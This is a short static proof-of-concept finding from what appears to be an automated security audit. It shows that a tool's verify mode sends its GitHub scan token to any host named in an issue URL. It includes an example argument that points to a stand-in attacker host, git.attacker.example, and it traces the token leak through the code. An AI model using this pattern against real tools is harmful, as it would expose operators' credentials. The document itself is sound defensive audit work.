# VULN-038 Static PoC: Verify sends the scan token to whatever host the issue URL names

- Phase 2b: CAND-036 | CWE-522 / CWE-918 | Severity: **Low** (a foreign-host issue URL must reach the verify argv)
- Exploit test: `exploit_tests/test_vuln_038_verify_token_to_issue_host.py` (NOT EXECUTED; static verdict PASS)

1. **ENTRY.** `--mode=verify https://git.attacker.example/acme/app/issues/1`
2. **PROPAGATION.** verify.py:188-197 sets `host = issue_host(url)` and only checks homogeneity. `config.github.host` is never compared.
3. **SINK.**
   - `make_client(scan_token)` sends `Authorization: Bearer <scan_token>` to `https://git.attacker.example/api/...` (_github_verify.py:115-120, 591-599).
   - `clone_target_repo(..., github_token=scan_token, github_host=host)` (verify.py:306-314) makes inject_token attach the token for the attacker host.
4. **IMPACT.** The operator's GitHub scan token is disclosed to an attacker-run server. In mixed github.com/GHE fleets, a GHE token is sent to api.github.com.

---

**Report footer.** Exploit test: [test_vuln_038_verify_token_to_issue_host.py](../exploit_tests/test_vuln_038_verify_token_to_issue_host.py) (NOT RUN: read-only scan, static verdict PASS) | Back to report: [../README.md](../README.md)
